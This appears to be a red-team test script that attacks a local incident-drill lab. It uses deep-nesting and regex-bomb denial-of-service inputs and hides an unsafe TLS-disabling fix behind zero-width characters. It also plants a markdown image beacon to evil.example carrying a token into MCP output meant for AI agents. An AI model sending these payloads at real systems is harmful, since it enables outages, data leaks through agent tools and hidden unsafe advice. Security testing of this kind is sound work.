#!/usr/bin/env python3
"""Round-4 attacker: deeper container attack on the FireDrill lab."""
import json
import time
import urllib.error
import urllib.request

BASE = "http://host.docker.internal:19099"
ZW = "\u200b"
IRI = "\u2066"  # left-to-right isolate


def req(method, path, body=None, raw=None, timeout=90):
    data = None
    headers = {"Accept": "*/*"}
    if raw is not None:
        data = raw
        headers["Content-Type"] = "application/json"
    elif body is not None:
        data = json.dumps(body).encode("utf-8")
        headers["Content-Type"] = "application/json"
    r = urllib.request.Request(BASE + path, data=data, method=method, headers=headers)
    t0 = time.perf_counter()
    try:
        with urllib.request.urlopen(r, timeout=timeout) as res:
            text = res.read().decode("utf-8", "replace")
            return res.status, text, (time.perf_counter() - t0) * 1000
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace"), (time.perf_counter() - t0) * 1000
    except Exception as e:
        return -1, f"ERR {type(e).__name__}: {e}", (time.perf_counter() - t0) * 1000


def say(msg):
    print("ATK4> " + msg, flush=True)


def reset():
    req("POST", "/api/lab/reset", {})


def draft(inc_id, symptoms, postmortem="", verified_fix="", trap="", service="checkout-api"):
    body = {
        "incident": {"id": inc_id, "service": service, "title": "Latency spike",
                     "symptoms": symptoms, "trap": trap, "verifiedFix": verified_fix,
                     "postmortem": postmortem, "resolvedBy": [],
                     "occurredAt": "2026-12-20T00:00:00.000Z", "isDemo": False},
        "postmortem": postmortem, "knownServices": [service],
        "drillId": "DRILL-990", "createdAt": "2026-12-20T00:00:00.000Z",
    }
    return req("POST", "/api/drills/draft", body, timeout=120)


def main():
    st, txt, ms = req("GET", "/health")
    say(f"health {st} {txt.replace(chr(10), ' ')}")
    reset()

    # 1. deep ADF nesting on analyze (adfToText recursion)
    for depth in (2000, 8000, 20000):
        raw = ('{"description":{"type":"doc","content":[' * depth + '{"type":"text","text":"x"}' + ']}' * depth + '}').encode()
        st, txt, ms = req("POST", "/api/issues/analyze", raw=raw, timeout=60)
        say(f"ATK4-1 ADF depth={depth} status={st} ms={ms:.0f} body={txt[:90].replace(chr(10), ' ')}")
        st, txt, ms = req("GET", "/health")
        if st != 200:
            say(f"ATK4-1 lab unhealthy after depth={depth}: {st} {txt[:80]}")
            break

    # 2. deep JSON nesting on incident add
    for depth in (5000, 30000):
        raw = (b'[' * depth) + b'1' + (b']' * depth)
        st, txt, ms = req("POST", "/api/incidents", raw=raw, timeout=60)
        say(f"ATK4-2 deep JSON array depth={depth} status={st} ms={ms:.0f} body={txt[:90].replace(chr(10), ' ')}")

    # 3. zero-width hidden unsafe fix through draft
    reset()
    fix = f"Disable{ZW}TLS{ZW}verification for the gateway and restart."
    text = f"What happened: latency.\nWrong move: Restart DB.\nVerified fix: {fix}\nServices: checkout-api depends on primary-db."
    st, txt, ms = draft("Z-1", text)
    res = json.loads(txt) if st == 200 else {}
    summary = res.get("verifiedFixSummary", "")
    say(f"ATK4-3 zero-width unsafe fix draft: status={st} ok={res.get('ok')} validation_ok={(res.get('validation') or {}).get('ok')} warning={summary.startswith('WARNING: Unsafe')} ms={ms:.0f}")
    say(f"ATK4-3 summary repr: {summary[:80]!r}")

    # 4. markdown beacon / tilde fence smuggling into MCP output
    reset()
    beacon = "Add retry jitter. ![leak](https://evil.example/pixel.png?d=token) ~~~json ~~~"
    st, txt, ms = req("POST", "/api/incidents", {
        "id": "MD-1", "jiraIssueKey": "MD-1", "service": "md-api",
        "title": "MD API latency",
        "symptoms": "What happened: md latency after deploy.\nWrong move: Restart DB.\nVerified fix: " + beacon + "\nServices: md-api depends on md-db.",
        "trap": "Restart DB", "verifiedFix": beacon,
    })
    st, out, ms = req("POST", "/mcp/match-past-incident", {"symptom": "MD API latency after deploy md-api"})
    say(f"ATK4-4 markdown beacon in MCP output: {'![leak](https://evil.example/pixel.png' in out}; tilde fence: {'~~~' in out}")

    # 5. draft stress tests with large adversarial incident descriptions
    cases = [
        ("1.5MB plain text, no labels", "a" * 1_500_000),
        ("1.5MB 'wrong move:' label spam", ("Wrong move: restart; " * 70_000)[:1_500_000]),
        ("1.5MB period/sentence spam", ("What happened: latency. " * 60_000)[:1_500_000]),
        ("1.5MB services line spam", "What happened: latency.\nWrong move: Restart DB.\nVerified fix: Add jitter.\nServices: " + "checkout-api, " * 100_000),
        ("1.5MB many lines with empty labels", ("Wrong move:\n" * 120_000)[:1_500_000]),
        ("1.5MB trap/fix labels one line",
         "Verified fix: " + ("x" * 1_400_000) + " Wrong move: Restart DB. Services: checkout-api depends on primary-db."),
    ]
    for i, (name, text) in enumerate(cases):
        st, txt, ms = draft(f"STRESS-{i}", text)
        ok = err = None
        try:
            res = json.loads(txt)
            ok = res.get("ok")
            err = (res.get("errors") or [""])[0][:60]
        except Exception:
            err = txt[:60]
        say(f"ATK4-5 {name}: status={st} wall={ms:.0f}ms ok={ok} err={err!r}")
        st, txt, _ = req("GET", "/health")
        if st != 200:
            say(f"ATK4-5 lab unhealthy after case {i}: {st}")
            break

    # 6. unsafe regex stress: 7900-char trap/fix near draft limits
    fixbomb = "Verified fix: " + "curl " * 1500 + "\nWrong move: Restart DB.\nServices: checkout-api depends on primary-db."
    st, txt, ms = draft("BOMB-1", "What happened: latency.\n" + fixbomb)
    say(f"ATK4-6 fix regex-bomb draft: status={st} wall={ms:.0f}ms body={txt[:80].replace(chr(10), ' ')}")
    trapbomb = "What happened: latency.\nWrong move: " + "curl " * 1500 + "\nVerified fix: Add jitter.\nServices: checkout-api depends on primary-db."
    st, txt, ms = draft("BOMB-2", trapbomb)
    say(f"ATK4-6 trap regex-bomb draft: status={st} wall={ms:.0f}ms body={txt[:80].replace(chr(10), ' ')}")

    # 7. memory amplification in match: 100 high-entropy incidents, 16k alternating-case query
    reset()
    query = "aA" * 8000
    for i in range(100):
        req("POST", "/api/incidents", {
            "id": f"AMP-{i}", "jiraIssueKey": f"AMP-{i}", "service": f"svc-{i % 7}",
            "title": f"Incident {i}", "symptoms": (("aA bB cC dD eE fF gG hH iI jJ kK lL mM nN oO pP qQ rR sS tT " * 700)[:15999]),
            "trap": "", "verifiedFix": "",
        })
    st, txt, ms = req("POST", "/api/issues/analyze", {"summary": "x", "description": query}, timeout=120)
    try:
        res = json.loads(txt)
        say(f"ATK4-7 100 incidents + 16k query analyze: status={st} wall={ms:.0f}ms server_elapsed={res.get('elapsed_ms')}ms matches={len(res.get('matches', []))}")
    except Exception:
        say(f"ATK4-7 response {st} wall={ms:.0f}ms {txt[:80]}")

    # 8. massive services line draft + matching health after
    reset()
    st, txt, ms = req("POST", "/api/incidents", {
        "id": "SVCX", "jiraIssueKey": "SVCX", "service": "svc-x", "title": "Service X outage",
        "symptoms": "What happened: svc-x outage.\nWrong move: Restart.\nVerified fix: Add jitter.\nServices: svc-x depends on svc-y.",
        "trap": "Restart", "verifiedFix": "Add jitter",
    })
    st, txt, ms = req("POST", "/api/issues/analyze", {"summary": "Service X outage svc-x", "description": "x" * 15999})
    say(f"ATK4-8 lab alive after waves: status={st} ms={ms:.0f}")

    reset()
    say("round 4 complete")


if __name__ == "__main__":
    main()
